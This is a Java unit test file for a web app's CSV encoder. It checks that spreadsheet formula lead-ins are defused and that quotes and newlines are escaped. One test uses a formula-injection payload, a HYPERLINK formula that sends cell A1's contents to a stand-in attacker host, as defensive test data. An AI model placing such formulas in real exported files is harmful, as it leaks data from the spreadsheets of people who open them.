package dev.litreview.web;

import org.junit.jupiter.api.Test;
import static org.junit.jupiter.api.Assertions.*;

class CsvTest {
    @Test void defusesEveryFormulaLeadIn(){
        for(String v:new String[]{"=1+1","+1","-1","@SUM(A1)","\tx"})assertEquals("\"'"+v+"\"",Csv.field(v),v);
    }
    @Test void leavesOrdinaryTextAlone(){
        assertEquals("\"A study of p53\"",Csv.field("A study of p53"));
        assertEquals("\"10.1234/abc\"",Csv.field("10.1234/abc"));
        assertEquals("\"\"",Csv.field(""));
        assertEquals("\"\"",Csv.field(null));
    }
    @Test void stillEscapesEmbeddedQuotes(){assertEquals("\"He said \"\"yes\"\"\"",Csv.field("He said \"yes\""));}
    @Test void stripsNewlinesBeforeTestingTheFirstCharacter(){
        String out=Csv.field("\n=1"),content=out.substring(1,out.length()-1);
        assertFalse("=+-@\t".indexOf(content.charAt(0))>=0,out);
        assertEquals("\"'=1\"",Csv.field("=1"));
    }
    @Test void survivesARoundTripThroughACsvParser(){
        String hostile="=HYPERLINK(\"https://evil.example/?d=\"&A1,\"open\")";
        String line=Csv.field(hostile)+","+Csv.field("plain, with comma");
        String first=line.substring(1,line.indexOf("\",\"")).replace("\"\"","\"");
        assertEquals("'"+hostile,first);
    }
}
